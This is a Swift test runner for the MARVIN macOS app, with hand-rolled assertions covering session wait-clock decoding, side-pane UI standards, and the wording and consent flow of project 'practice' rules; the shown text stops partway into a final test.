// MARVINTests — small executable test runner for the pure helpers
// that ADR-0022 introduces. We don't use XCTest / Swift Testing
// because the user's local toolchain (Command Line Tools, no
// Xcode.app) doesn't link those frameworks via SPM. A plain
// executable with hand-rolled assertions runs cleanly via
// `swift run MARVINTests`.
//
// Exit code 0 = all tests passed. Any failure prints the test name
// and exits non-zero so CI can gate on the run.
//
// New tests: declare them with `test("name") { ... }`. Inside the
// closure call `expect(actual, equals: expected, "label")` or
// `expect(condition, "label")` to record an assertion. Both flow
// through the same accumulator so a single failure doesn't stop
// the run — every test reports.

import Foundation
import MARVINLogic

/// Minimal box for values written from the watcher's queue and read from the
/// test thread. `@State`-free, lock-based — the tests are not @MainActor.
/// Runs the main run loop for `seconds` instead of blocking it. Anything that
/// delivers via `DispatchQueue.main.async` — which is every callback aimed at
/// SwiftUI — is invisible to a test that sleeps or waits on a semaphore.
func pumpRunLoop(for seconds: TimeInterval) {
    let end = Date().addingTimeInterval(seconds)
    while Date() < end {
        RunLoop.current.run(mode: .default, before: Date().addingTimeInterval(0.02))
    }
}

final class Locked<T>: @unchecked Sendable {
    private var value: T
    private let lock = NSLock()
    init(_ v: T) { value = v }
    func get() -> T { lock.lock(); defer { lock.unlock() }; return value }
    func set(_ v: T) { lock.lock(); value = v; lock.unlock() }
}


// MARK: - Tiny test harness

private struct TestFailure {
    let suite: String
    let test: String
    let label: String
    let detail: String
}

private final class TestRunner {
    var currentSuite: String = ""
    var currentTest: String = ""
    var failures: [TestFailure] = []
    var passedAssertions: Int = 0

    func test(_ name: String, _ body: () -> Void) {
        currentTest = name
        body()
    }

    func suite(_ name: String, _ body: () -> Void) {
        currentSuite = name
        body()
        currentSuite = ""
    }

    func expect<T: Equatable>(_ actual: T, equals expected: T, _ label: String) {
        if actual == expected {
            passedAssertions += 1
        } else {
            failures.append(TestFailure(
                suite: currentSuite,
                test: currentTest,
                label: label,
                detail: "expected \(expected) but got \(actual)"
            ))
        }
    }

    func expect(_ condition: Bool, _ label: String) {
        if condition {
            passedAssertions += 1
        } else {
            failures.append(TestFailure(
                suite: currentSuite,
                test: currentTest,
                label: label,
                detail: "condition was false"
            ))
        }
    }
}

private let runner = TestRunner()

// MARK: - watch feed: the honest wait clock and the restart mark (ADR-0130 addendum, 2026-11-24)
//
// `waitingOn` gains `waitingSince` (when the tab began to wait), `jobs` (how many waits)
// and `cause` (`restart`); the snapshot gains `sidecarStartedAt`. All optional:
// a row or a response from an older sidecar still decodes, and nothing is guessed.

runner.suite("watch-feed-wait-clock") {
    runner.test("a waitingOn with the new fields decodes them") {
        let json = #"{"rows":[{"marvinSessionId":"w","state":"waiting","waitingOn":{"kind":"wakeup","label":"gated commit rerun after restart: baseline","since":"2026-11-24T20:37:07.000Z","waitingSince":"2026-11-24T20:27:54.000Z","jobs":3,"cause":"restart"}}],"sidecarStartedAt":"2026-11-24T19:49:00.000Z"}"#
        let w = SessionWatchRowWire.decodeSnapshot(Data(json.utf8))?.first?.waitingOn
        runner.expect(w?.waitingSince, equals: "2026-11-24T20:27:54.000Z", "when the tab began to wait")
        runner.expect(w?.jobs, equals: 3, "how many waits")
        runner.expect(w?.cause, equals: "restart", "the structural cause")
        runner.expect(w?.since, equals: "2026-11-24T20:37:07.000Z", "this wait's own start is kept")
        runner.expect(SessionWatchRowWire.decodeSidecarStartedAt(Data(json.utf8)), equals: "2026-11-24T19:49:00.000Z", "the sidecar's start")
    }

    runner.test("a waitingOn from an older sidecar, and a response without sidecarStartedAt, still decode") {
        let json = #"{"rows":[{"marvinSessionId":"w","state":"waiting","waitingOn":{"kind":"job","label":"build","since":"2026-11-11T10:00:00.000Z"}}]}"#
        let w = SessionWatchRowWire.decodeSnapshot(Data(json.utf8))?.first?.waitingOn
        runner.expect(w?.kind, equals: "job", "kind")
        runner.expect(w?.since, equals: "2026-11-11T10:00:00.000Z", "since")
        runner.expect(w?.waitingSince == nil, "no waitingSince")
        runner.expect(w?.jobs == nil, "no jobs")
        runner.expect(w?.cause == nil, "no cause")
        runner.expect(SessionWatchRowWire.decodeSidecarStartedAt(Data(json.utf8)) == nil, "no start time")
    }

    runner.test("the new fields reach the ledger entry the pane reads") {
        var l = SessionLedger()
        let json = #"{"rows":[{"marvinSessionId":"w","state":"waiting","waitingOn":{"kind":"job","since":"2026-11-24T20:37:07.000Z","waitingSince":"2026-11-24T20:27:54.000Z","jobs":2}}]}"#
        l.apply(snapshot: SessionWatchRowWire.decodeSnapshot(Data(json.utf8))!, now: Date())
        runner.expect(l["w"]?.waitingOn?.waitingSince, equals: "2026-11-24T20:27:54.000Z", "kept on the entry")
        runner.expect(l["w"]?.waitingOn?.jobs, equals: 2, "kept on the entry")
    }

    runner.test("the wait every surface shows begins when the last turn ended, not when its job was started") {
        var l = SessionLedger()
        let json = #"{"rows":[{"marvinSessionId":"w","state":"waiting","waitingOn":{"kind":"job","since":"2026-11-24T16:01:00.000Z","waitingSince":"2026-11-24T20:30:00.000Z"}},{"marvinSessionId":"old","state":"waiting","waitingOn":{"kind":"job","since":"2026-11-24T20:37:07.000Z"}}]}"#
        l.apply(snapshot: SessionWatchRowWire.decodeSnapshot(Data(json.utf8))!, now: Date())
        runner.expect(l["w"]?.waitSince, equals: SessionLedger.parseISO("2026-11-24T20:30:00.000Z"), "the end of its last turn")
        runner.expect(l["old"]?.waitSince, equals: SessionLedger.parseISO("2026-11-24T20:37:07.000Z"), "an older sidecar: this wait's start")
        let now = SessionLedger.parseISO("2026-11-24T20:44:00.000Z")!
        runner.expect(SessionRowText.stateSentence(.waiting, l["w"]!, now: now), equals: "Waiting 14 min", "the job runs since 4 h 43 min")
        runner.expect(l["w"]?.isLongWait(now: now), equals: false, "14 minutes is ordinary")
        runner.expect(l["w"]?.isLongWait(now: now.addingTimeInterval(60)), equals: true, "15 minutes is long")
        runner.expect(l["w"]?.waitCause == nil, "no cause given")
    }

    runner.test("a working tab counts from the start of the turn that runs now") {
        var l = SessionLedger()
        let t = Date(timeIntervalSince1970: 1_800_000_000)
        func at(_ minutes: Double) -> Date { t.addingTimeInterval(minutes * 60) }
        func turn(_ id: String, from: Double, to: Double?) {
            l.apply(.registered(sessionId: "s", turnId: id, kind: "machine", startedAt: at(from).timeIntervalSince1970 * 1000), now: at(from))
            if let to { l.apply(.ended(sessionId: "s", turnId: id, outcome: .completed, costUsd: nil), now: at(to)) }
        }
        turn("t1", from: 0, to: 100)
        turn("t2", from: 200, to: nil)
        runner.expect(SessionRowText.stateSentence(.working, l["s"]!, now: at(203)), equals: "Working 3m", "from the feed")
        var restarted = SessionLedger()
        let row = #"{"rows":[{"marvinSessionId":"s","state":"working","turn":{"turnId":"t2","kind":"machine","startedAt":"\#(ISO8601DateFormatter().string(from: at(200)))"}}]}"#
        restarted.apply(snapshot: SessionWatchRowWire.decodeSnapshot(Data(row.utf8))!, now: at(203))
        runner.expect(SessionRowText.stateSentence(.working, restarted["s"]!, now: at(203)), equals: "Working 3m", "after a start of the app")
    }

    runner.test("a worktree git has not delivered yet keeps the one already known") {
        var l = SessionLedger()
        func apply(_ row: String) { l.apply(snapshot: SessionWatchRowWire.decodeSnapshot(Data(#"{"rows":[\#(row)]}"#.utf8))!, now: Date()) }
        apply(#"{"marvinSessionId":"w","state":"idle","worktree":{"slug":"a","branch":"marvin/tab/a","state":"session","commits":2,"dirty":false}}"#)
        apply(#"{"marvinSessionId":"w","state":"idle","worktree":null,"diff":null,"notKnownYet":["worktree","diff"]}"#)
        runner.expect(l["w"]?.worktree?.commits, equals: 2, "not known is not gone")
        apply(#"{"marvinSessionId":"w","state":"idle","worktree":null}"#)
        runner.expect(l["w"]?.worktree == nil, "a known none clears it")
    }

    runner.test("a wait re-queued by a restart says so in its label") {
        runner.expect(SessionWait.label(kind: "wakeup", label: "gated commit", cause: "restart"), equals: "gated commit (re-queued by a restart)", "structural cause, not the text")
        runner.expect(SessionWait.label(kind: "job", label: "gated commit", cause: nil), equals: "gated commit", "no cause")
        runner.expect(SessionWait.label(kind: "job", label: "gated commit", cause: "something-new"), equals: "gated commit", "an unknown cause is ignored")
    }
}

// MARK: - pane standard (kit agent, 2026-11-25)
//
// One standard for every side pane: the type scale, the group disclosure state,
// the row action rule, filter, keyboard movement, and the guards that keep a
// pane from growing a private header, row or section header again. Rules live in
// `MARVINLogic/PaneStandard.swift` (+ `PaneSourceScan.swift`, `LibraryPlan.swift`,
// `PracticeScoreBand.swift`); `docs/design/pane-standard.md` is the prose. The two
// guards at the end read `macos/MARVIN/*.swift` from disk.

private let paneStdSources = PaneSourceScan.loadPaneSources(
    macosDir: URL(fileURLWithPath: #filePath).deletingLastPathComponent().deletingLastPathComponent().path)

private let heightGuardSources = PaneSourceScan.loadHeightGuardSources(
    macosDir: URL(fileURLWithPath: #filePath).deletingLastPathComponent().deletingLastPathComponent().path)

runner.suite("pane standard") {
    runner.test("nothing a person must read is below 11 pt") {
        for (name, pt) in PaneTypeScale.tokens {
            runner.expect(pt >= PaneTypeScale.minimumPoints, "\(name) is \(pt) pt")
        }
        runner.expect(PaneTypeScale.minimumPoints, equals: 11, "the floor")
    }

    runner.test("the spacing scale only climbs") {
        let s = PaneSpacing.scale
        runner.expect(s == s.sorted(), "ascending")
        runner.expect(Set(s).count, equals: s.count, "no duplicate steps")
        runner.expect(PaneSpacing.gutter, equals: 10, "the gutter every header, group and row shares")
    }

    runner.test("a filter matches every word, in any field, ignoring case and accents") {
        runner.expect(PaneFilter.matches("", in: ["anything"]), "an empty query keeps everything")
        runner.expect(PaneFilter.matches("  ", in: ["anything"]), "so does a blank one")
        runner.expect(PaneFilter.matches("graph first", in: ["graphify", "Query the graph first"]), "both words, across fields")
        runner.expect(!PaneFilter.matches("graph zebra", in: ["graphify", "Query the graph first"]), "one missing word excludes")
        runner.expect(PaneFilter.matches("CAFE", in: ["Café menu"]), "accents and case fold")
        runner.expect(PaneFilter.isActive(" x "), "a word is a filter")
        runner.expect(!PaneFilter.isActive("   "), "blank is not")
    }

    runner.test("a group is open unless the person closed it, and remembers") {
        var s = PaneCollapseState()
        runner.expect(!s.isCollapsed("finished", default: false), "open by default")
        runner.expect(s.isCollapsed("suggested", default: true), "a group can start closed")
        s = s.toggled("finished", default: false)
        runner.expect(s.isCollapsed("finished", default: false), "closed by the person")
        s = s.toggled("suggested", default: true)
        runner.expect(!s.isCollapsed("suggested", default: true), "opened by the person")
        let again = PaneCollapseState(storage: s.storage)
        runner.expect(again, equals: s, "survives a round trip through its storage")
        s = s.toggled("finished", default: false)
        runner.expect(s.storage["finished"] == nil, "back at the default leaves no override behind")
    }

    runner.test("an active filter shows its matches even in a closed group") {
        runner.expect(PaneCollapseState.isShown(collapsed: true, filterActive: true), "search opens it")
        runner.expect(!PaneCollapseState.isShown(collapsed: true, filterActive: false), "closed stays closed")
        runner.expect(PaneCollapseState.isShown(collapsed: false, filterActive: false), "open is open")
        runner.expect(PaneCollapseState.defaultsKey(pane: "skills"), equals: "marvin.pane.skills.collapsedGroups", "one key per pane")
    }

    runner.test("a row shows at most one action; the rest wait in the menu") {
        let plan = PaneRowActionPlan.plan([
            PaneRowAction(id: "view", role: .normal),
            PaneRowAction(id: "update", role: .primary),
            PaneRowAction(id: "remove", role: .destructive),
            PaneRowAction(id: "copy", role: .normal),
            PaneRowAction(id: "build", role: .primary),
        ])
        runner.expect(plan.visible, equals: "update", "the first primary is the visible one")
        runner.expect(plan.menu, equals: ["view", "copy", "build", "remove"], "a second primary joins the menu; destructive goes last")
    }

    runner.test("no primary means nothing visible, and a destructive is never visible") {
        let plan = PaneRowActionPlan.plan([
            PaneRowAction(id: "remove", role: .destructive),
            PaneRowAction(id: "view", role: .normal),
        ])
        runner.expect(plan.visible == nil, "nothing is promoted by guessing")
        runner.expect(plan.menu, equals: ["view", "remove"], "destructive last")
        runner.expect(PaneRowActionPlan.plan([]).menu.isEmpty, "no actions, no menu")
        runner.expect(PaneRowActionPlan.plan([PaneRowAction(id: "a", role: .primary)]).menu.isEmpty, "a lone primary needs no menu")
    }

    runner.test("a group's bulk action names how many it will touch") {
        runner.expect(PaneBulkAction.title("Update all", count: 3), equals: "Update all (3)", "count in the label")
        runner.expect(PaneBulkAction.title("Update all", count: 1), equals: "Update", "one is not 'all'")
        runner.expect(PaneBulkAction.title("Update all", count: 0), equals: "Update all", "none: the plain label, disabled by the caller")
    }

    runner.test("arrow keys move a selection and stop at the ends") {
        let ids = ["a", "b", "c"]
        runner.expect(PaneKeyNav.move(.down, from: nil, in: ids), equals: "a", "down from nothing lands on the first")
        runner.expect(PaneKeyNav.move(.up, from: nil, in: ids), equals: "c", "up from nothing lands on the last")
        runner.expect(PaneKeyNav.move(.down, from: "a", in: ids), equals: "b", "down")
        runner.expect(PaneKeyNav.move(.down, from: "c", in: ids), equals: "c", "no wrap at the bottom")
        runner.expect(PaneKeyNav.move(.up, from: "a", in: ids), equals: "a", "no wrap at the top")
        runner.expect(PaneKeyNav.move(.first, from: "c", in: ids), equals: "a", "home")
        runner.expect(PaneKeyNav.move(.last, from: "a", in: ids), equals: "c", "end")
        runner.expect(PaneKeyNav.move(.down, from: "gone", in: ids), equals: "a", "a selection that left the list restarts")
        runner.expect(PaneKeyNav.move(.down, from: nil, in: []) == nil, "an empty list selects nothing")
    }

    runner.test("typing jumps to the next title that starts with it") {
        let rows = [(id: "1", title: "graphify"), (id: "2", title: "grep-tools"), (id: "3", title: "pdf"), (id: "4", title: "pr-review")]
        var t = PaneTypeAhead()
        let t0 = Date(timeIntervalSince1970: 1000)
        runner.expect(t.type("p", at: t0, rows: rows, from: nil), equals: "3", "p goes to pdf")
        runner.expect(t.type("r", at: t0.addingTimeInterval(0.4), rows: rows, from: "3"), equals: "4", "pr goes to pr-review")
        runner.expect(t.type("x", at: t0.addingTimeInterval(0.6), rows: rows, from: "4") == nil, "no match keeps the selection")
        runner.expect(t.type("g", at: t0.addingTimeInterval(5), rows: rows, from: "4"), equals: "1", "a pause starts a new word")
        runner.expect(t.type("r", at: t0.addingTimeInterval(5.2), rows: rows, from: "1"), equals: "1", "gr is a word; graphify still matches")
        var u = PaneTypeAhead()
        runner.expect(u.type("g", at: t0, rows: rows, from: "1"), equals: "2", "one letter again cycles to the next match")
    }

    runner.test("a score is a word first, with the number as the proof") {
        runner.expect(PracticeScoreBand.band(0.91), equals: .high, "high")
        runner.expect(PracticeScoreBand.band(0.67), equals: .medium, "meets the 0.6 proposal bar")
        runner.expect(PracticeScoreBand.band(0.59), equals: .low, "below the bar")
        runner.expect(PracticeScoreBand.band(0.4, proposalBar: 0.3), equals: .medium, "the bar is the project's own")
        runner.expect(PracticeScoreBand.summary(0.67), equals: "Medium · 0.67", "word and number")
        runner.expect(PracticeScoreBand.legend.contains("0 to 1"), "the legend names the scale")
        runner.expect(PracticeScoreBand.legend.contains("0.60"), "and the bar a finding must clear")
    }

    runner.test("the places of a rule say which ones the assistant can ignore") {
        runner.expect(PracticePlace.deny.explanation.contains("cannot ignore"), "a stop holds")
        for place in [PracticePlace.nudge, .prompt, .file] {
            runner.expect(place.explanation.contains("can ignore"), "\(place.rawValue) is honest")
        }
        runner.expect(PracticePlace.offered(["prompt", "nudge", "deny", "file"], recommended: "deny").first == .deny, "the recommended place is first")
        runner.expect(PracticePlace.offered(["prompt", "file"], recommended: "deny") == [.prompt, .file], "a place that is not offered is not recommended")
        runner.expect(PracticePlace.offered(nil, recommended: nil).isEmpty, "an engine without places")
        runner.expect(PracticePlace.word("later"), equals: "later", "an unknown tier is shown as it is")
        for place in PracticePlace.allCases {
            runner.expect(place.action.count <= 14, "\(place.rawValue): the button of a row fits a narrow pane")
        }
        runner.expect(PracticePlace.file.action.hasSuffix("…") && PracticePlace.file.menuTitle.hasSuffix("…"), "the file is shown before it is written")
    }

    runner.test("the working rules say in one line what a project works with") {
        runner.expect(PracticeChoiceWords.status("own", own: 1, marvin: 20), equals: "Yours: 1 · MARVIN’s: 20", "both lists")
        runner.expect(PracticeChoiceWords.status("own", own: 0, marvin: 0), equals: "No rule is on", "an empty list")
        runner.expect(PracticeChoiceWords.status("template", own: 4, marvin: 22), equals: "22 rules, as they are built", "the template")
        runner.expect(PracticeChoiceWords.status("blank", own: 4, marvin: 0), equals: "The assistant works as it likes", "not the words of its title again")
        runner.expect(PracticeChoiceWords.title("blank"), equals: "No rules", "the title says it")
    }

    runner.test("what makes a rule do more waits for its text; what makes it do less does not") {
        for id in ["reactivate", "on", "promote", "promote-menu", "escalate", "approve-global", "brake-always", "place-deny", "place-prompt", "place-file"] {
            runner.expect(PracticeConsent.widens(id), id)
        }
        for id in ["retire", "off", "brake-twice", "edit", "draft", "try", "dismiss", "fixed", "line-out", "read"] {
            runner.expect(!PracticeConsent.widens(id), id)
        }
        runner.expect(PracticeConsent.widens("tier-deny", tier: "nudge") && PracticeConsent.widens("tier-nudge", tier: "prompt"), "firmer")
        runner.expect(!PracticeConsent.widens("tier-prompt", tier: "nudge") && !PracticeConsent.widens("tier-nudge", tier: "deny"), "softer")
        let asked = { (status: Int, body: String) in PracticeConsent.question(status: status, body: Data(body.utf8)) }
        runner.expect(asked(409, #"{"ok":false,"error":"No review then.","needsConfirm":true}"#), equals: "No review then.", "a question, in the engine's words")
        runner.expect(asked(409, #"{"ok":false,"error":"Not with this list."}"#) == nil && asked(403, #"{"error":"x","needsConfirm":true}"#) == nil, "a refusal is no question")
        runner.expect(PracticeConsent.widens("tier-later", tier: "deny") && PracticeConsent.widens("tier-nudge", tier: "later"), "a tier it does not know")
    }

    runner.test("what a rule becomes when it is made firmer") {
        runner.expect(PracticeConsent.firmer("prompt") ?? "", equals: "nudge", "advice becomes a reminder")
        runner.expect(PracticeConsent.firmer("nudge") ?? "", equals: "deny", "a reminder becomes a stop")
        runner.expect(PracticeConsent.firmer("deny") == nil && PracticeConsent.firmer("file") == nil && PracticeConsent.firmer("later") == nil, "nothing is firmer, or it is not known")
    }

    runner.test("a finding is accepted only with the rule's text and tier") {
        let offer = PracticeConsent.Offer(text: "Run the tests\u{200B} first", tier: "nudge")
        runner.expect(offer?.tier ?? "", equals: "nudge", "both are there")
        runner.expect(offer?.text.hidden ?? 0, equals: 1, "what cannot be seen is marked")
        runner.expect(PracticeConsent.Offer(text: nil, tier: "nudge") == nil, "no text")
        runner.expect(PracticeConsent.Offer(text: " \n", tier: "nudge") == nil, "an empty text")
        runner.expect(PracticeConsent.Offer(text: "a", tier: nil) == nil && PracticeConsent.Offer(text: "a", tier: "") == nil, "no tier")
        runner.expect(PracticeConsent.notSent.contains("was not sent"), "said plainly")
    }

    runner.test("an approval always carries the rule's text as it was shown") {
        let shown = "Run the tests\u{200B} first\n"
        let body = PracticeConsent.approval(projectId: "p", id: "f1", tier: "nudge", global: false, shown: shown)
        runner.expect(body["ruleText"] as? String ?? "none", equals: shown, "to the last character")
        runner.expect(body["message"] == nil, "words of their own only when they were written")
        runner.expect([body["projectId"], body["id"], body["action"], body["tier"]].compactMap { $0 as? String }, equals: ["p", "f1", "approve", "nudge"], "what is approved")
        let own = PracticeConsent.approval(projectId: "p", id: "f1", tier: nil, global: true, shown: "Mine", message: "Mine")
        runner.expect([own["ruleText"], own["message"]].compactMap { $0 as? String }, equals: ["Mine", "Mine"], "also with their own words")
        runner.expect(own["global"] as? Bool == true && own["tier"] == nil, "no tier is made up")
        let service = (try? String(contentsOf: EngineSource.root.appendingPathComponent("macos/MARVIN/PracticeService.swift"), encoding: .utf8)) ?? ""
        runner.expect(service.contains("PracticeConsent.approval(") && !service.contains("\"approve\""), "the app builds an approval nowhere else")
    }

    runner.test("the engine is sent the words that were shown") {
        runner.expect(PracticeConsent.words(" Read the error first.\n") ?? "", equals: "Read the error first.", "as the engine trims them")
        runner.expect(PracticeConsent.words(" \n") == nil, "nothing to accept")
        runner.expect(PracticeConsent.words(String(repeating: "a", count: 1200)) != nil, "the longest text")
        runner.expect(PracticeConsent.words(String(repeating: "a", count: 1201)) == nil, "the engine would cut it, so it is not sent")
        runner.expect(PracticeConsent.words(String(repeating: "\u{1F600}", count: 601)) == nil, "counted as the engine counts")
    }

    runner.test("a title in front of a sentence ends like one") {
        runner.expect(PracticeChoiceWords.sentence("Review before commit"), equals: "Review before commit.", "a title")
        runner.expect(PracticeChoiceWords.sentence("Work is reviewed."), equals: "Work is reviewed.", "a sentence")
        runner.expect(PracticeChoiceWords.sentence("Is it done? "), equals: "Is it done?", "a question")
        runner.expect(PracticeChoiceWords.sentence("You asked for “less”."), equals: "You asked for “less”.", "a quote")
    }

    runner.test("the form never says that a stop holds when it gives way") {
        var form = PracticeRuleForm()
        form.paths = "src/**"
        runner.expect(form.effect.contains("twice") && form.effect.contains("name a skill"), "without a skill it gives way, and says what would change that")
        runner.expect(!form.effect.contains("cannot ignore"), "and claims nothing more")
        form.skills = "review"
        runner.expect(form.effect, equals: PracticePlace.deny.explanation, "always")
        form.alwaysStop = false
        runner.expect(form.effect.contains("twice") && !form.effect.contains("cannot ignore"), "the user let it give way")
        form.place = .nudge
        runner.expect(form.effect, equals: PracticePlace.nudge.explanation, "a reminder")
    }

    runner.test("a switch of the rule set says what happens to the user's own rules") {
        let away = PracticeChoiceWords.switchLines(on: [], off: ["a", "b"], changed: [], ownRules: false, own: 1)
        runner.expect(away[0], equals: "Goes off: 2 rules", "what goes off")
        runner.expect(away[1], equals: "Your 1 own rule is set aside and comes back with “Your own”.", "nothing is lost")
        runner.expect(away.last?.contains("next session") == true, "when the words change")
        let same = PracticeChoiceWords.switchLines(on: [], off: [], changed: [], ownRules: true, own: 0)
        runner.expect(same[0], equals: "Nothing changes for the assistant.", "no difference")
    }

    runner.test("only what waits for a decision stands under “Needs a decision”") {
        for state in ["proposed", "regressed"] {
            runner.expect(PracticeGroup.of(state: state, covered: false) == .decide, state)
            runner.expect(PracticeGroup.of(state: state, covered: true) == .know, "\(state), and a rule takes care of it")
        }
        runner.expect(PracticeGroup.of(state: "report", covered: false) == .know, "a fact")
        for state in ["active", "fixed", "confirmed", "dismissed"] {
            runner.expect(PracticeGroup.of(state: state, covered: false) == .decided && PracticeGroup.of(state: state, covered: true) == .decided, state)
        }
        runner.expect(PracticeGroup.of(state: "observed", covered: true) == .below, "below the bar")
    }

    runner.test("a share names its cases, and a percentage needs twenty of them") {
        runner.expect(PracticeShare.judged(4, rate: 4.0 / 7) ?? "", equals: "4 of 7 times it could be judged", "few cases")
        runner.expect(PracticeShare.judged(3, rate: 1) ?? "", equals: "3 of 3 times it could be judged", "never right")
        runner.expect(PracticeShare.judged(4, rate: 0.2) ?? "", equals: "4 of 20 times it could be judged (20%)", "enough of them")
        runner.expect(PracticeShare.judged(23, rate: 23.0 / 2187) ?? "", equals: "23 of 2187 times it could be judged (1.1%)", "a small share keeps a decimal")
        runner.expect(PracticeShare.judged(0, rate: 0) == nil, "nothing to say")
        runner.expect(PracticeShare.since("rule", hits: 1, of: 12, before: (9, 38)), equals: "Since the rule: 1 of 12 sessions. Before: 9 of 38 sessions (24%)", "both sides")
        runner.expect(PracticeShare.since("fix", hits: 0, of: 1, before: nil), equals: "Since the fix: 0 of 1 session", "what was before is not known")
    }

    runner.test("a run reads as sentences") {
        runner.expect(PracticeRunWords.title("schedule"), equals: "Nightly run", "by itself")
        runner.expect(PracticeRunWords.title("backtest"), equals: "Full recount", "everything again")
        runner.expect(PracticeRunWords.title("manual"), equals: "Started by you", "by hand")
        runner.expect(PracticeRunWords.summary(read: 1, new: 6, proposed: 3), equals: "1 session read · 6 new · 3 for you to decide", "one line")
        runner.expect(PracticeRunWords.detail(again: 4, counted: 11, open: 1, ms: 1840), equals: "4 earlier findings came up again. 11 events counted in all. 1 session was still going and waits for the next run. It took 1 second.", "all of it")
        runner.expect(PracticeRunWords.detail(again: 1, counted: 0, open: 0, ms: 90), equals: "1 earlier finding came up again. 0 events counted in all. It took less than a second.", "nothing left out")
        runner.expect(PracticeRunWords.detail(again: 0, counted: 1, open: 2, ms: 180_000).hasSuffix("2 sessions were still going and wait for the next run. It took 3 minutes."), "a long one")
        for word in ["dismissed", "solved", "cannot be undone", "Your rules stay"] { runner.expect(PracticeRunWords.reset.contains(word), word) }
    }

    runner.test("a rule says how it gives way and how often it did") {
        runner.expect(PracticeBrakeWords.text(brake: "always", passes: "twice").hasPrefix("Always stops"), "the brake it is built with")
        runner.expect(PracticeBrakeWords.text(brake: "always", passes: "twice").contains("cannot be met"), "and what happens when nothing can meet it")
        runner.expect(PracticeBrakeWords.text(brake: "twice", passes: "session").contains("in a session"), "each rule gives way in its own time")
        runner.expect(PracticeBrakeWords.giveWay(passes: "once"), equals: "Stop Once, Then Let It Pass", "the menu says it too")
        runner.expect(PracticeBrakeWords.text(brake: nil, passes: ""), equals: "", "advice has no brake")
        runner.expect(PracticeBrakeWords.tally(fired: 0, passed: 0), equals: "Has not acted yet", "never")
        runner.expect(PracticeBrakeWords.tally(fired: 14, passed: 3), equals: "Acted 14 times, let through 3", "both counts")
        runner.expect(PracticeBrakeWords.tally(fired: 14, passed: 3, since: "3 December"), equals: "Acted 14 times since 3 December, let through 3", "from when")
        runner.expect(PracticeBrakeWords.tally(fired: 0, passed: 0, since: "3 December"), equals: "Has not acted yet", "no day for nothing")
        runner.expect(PracticeBrakeWords.notCounted(tier: "prompt"), equals: "Advice, not counted", "advice has no moment")
        runner.expect(PracticeBrakeWords.notCounted(tier: "nudge"), equals: "Reminder, not counted", "not “never”")
    }

    runner.test("trying a rule reads as a sentence") {
        runner.expect(
            PracticeTryWords.text(watched: true, fired: 14, sessions: 6, read: 40, inWindow: 40, days: 30, complete: true, estimate: false),
            equals: "In the last 30 days it would have acted 14 times in 6 of 40 sessions.", "a count")
        let partial = PracticeTryWords.text(watched: true, fired: 0, sessions: 0, read: 3, inWindow: 9, days: 30, complete: false, estimate: false)
        runner.expect(partial.contains("would not have acted") && partial.contains("3 of 9"), "an unfinished read says so")
        runner.expect(PracticeTryWords.text(watched: false, fired: 0, sessions: 0, read: 0, inWindow: 0, days: 30, complete: true, estimate: false).hasPrefix("Advice"), "advice")
    }

    runner.test("the project's file is shown where it changes") {
        let rows = PracticeLineDiff.rows(before: "a\nb\nc\nd\n", after: "a\nb\nc\nnew\nd\n")
        runner.expect(rows.map(\.text), equals: ["b", "c", "new", "d"], "two lines around it, and no row for the end of the file")
        runner.expect(rows.filter { $0.kind == .added }.map(\.text), equals: ["new"], "one line is new")
        runner.expect(PracticeLineDiff.rows(before: "a\nx\n", after: "a\n").filter { $0.kind == .removed }.map(\.text), equals: ["x"], "one is gone")
        runner.expect(PracticeLineDiff.rows(before: "a", after: "a").isEmpty, "no change")
        runner.expect(PracticeLineDiff.rows(before: "", after: "a\n").map(\.text), equals: ["a"], "a new file has only new lines")
    }

    runner.test("the form recommends a stop, and advice where nothing can be checked") {
        var form = PracticeRuleForm()
        runner.expect(form.missing, equals: "Write the rule as a sentence.", "empty")
        form.text = "Never edit generated files"
        runner.expect(form.missing, equals: "Name at least one path.", "no path")
        form.paths = "src/gen/**, build/**"
        runner.expect(form.missing == nil, "complete")
        runner.expect(form.chosen == .deny && !form.canAlwaysStop, "a stop that nothing can lift gives way")
        runner.expect(form.body["brake"] as? String, equals: "twice", "and says so")
        runner.expect((form.body["when"] as? [String: Any])?["paths"] as? [String] == ["src/gen/**", "build/**"], "the paths")
        form.skills = "pr-review"
        runner.expect(form.body["brake"] as? String, equals: "always", "a skill can lift it")
        form.moment = .always
        runner.expect(form.chosen == .prompt && form.body["brake"] == nil, "advice")
        runner.expect(!form.places.contains(.deny), "no stop without a moment")
    }

    runner.test("an empty search and a failed load each say one thing and offer one way out") {
        let f = PaneEmptyState.filtered(query: "zeta", noun: "skills")
        runner.expect(f.headline, equals: "No skills match “zeta”", "names the query")
        runner.expect(f.symbol, equals: "magnifyingglass", "glyph")
        let e = PaneEmptyState.couldNotLoad("skills", reason: "The sidecar did not answer.")
        runner.expect(e.headline, equals: "Could not load skills", "one sentence")
        runner.expect(e.hint, equals: "The sidecar did not answer.", "and the reason")
    }

    // MARK: guards: a pane never grows its own chrome again

    runner.test("guard: the scan reads the pane files it is named for") {
        runner.expect(paneStdSources.count >= 15, "found \(paneStdSources.count) pane files")
        runner.expect(paneStdSources["SkillsPane.swift"] != nil, "SkillsPane.swift is scanned")
        runner.expect(paneStdSources["PaneHeader.swift"] != nil, "the kit is scanned for text size")
    }

    runner.test("guard: no pane file defines its own header, row or section header") {
        let hits = PaneSourceScan.privateChromeViolations(in: paneStdSources, allowlist: PaneSourceScan.migrating)
        runner.expect(hits.isEmpty, "private chrome outside the kit and the allowlist: \(hits.joined(separator: "; "))")
        // The scan is not vacuous: it finds the shapes it is named for.
        runner.expect(!PaneSourceScan.privateChromeViolations(in: ["Fake.swift": "private func sectionHeader(_ t: String) -> some View { Text(t) }"], allowlist: [:]).isEmpty, "a private sectionHeader is caught")
        runner.expect(!PaneSourceScan.privateChromeViolations(in: ["Fake.swift": "@ViewBuilder\nprivate func installedRow(a: Int) -> some View {\n    HStack { Text(\"\") }\n}"], allowlist: [:]).isEmpty, "a private row is caught")
        runner.expect(!PaneSourceScan.privateChromeViolations(in: ["Fake.swift": "struct FooRow: View {\n var body: some View { Text(\"\") }\n}"], allowlist: [:]).isEmpty, "a private row type is caught")
        runner.expect(PaneSourceScan.privateChromeViolations(in: ["Fake.swift": "private func skillRow(a: Int) -> some View {\n    PaneListRow(title: \"x\")\n}"], allowlist: [:]).isEmpty, "a row built from the kit is fine")
        runner.expect(PaneSourceScan.privateChromeViolations(in: ["Fake.swift": "private func skillRow(a: Int) -> some View { Text(\"\") }"], allowlist: ["Fake.swift": "someone"]).isEmpty, "an allowlisted file is skipped")
    }

    runner.test("guard: no pane file sets text below 11 pt") {
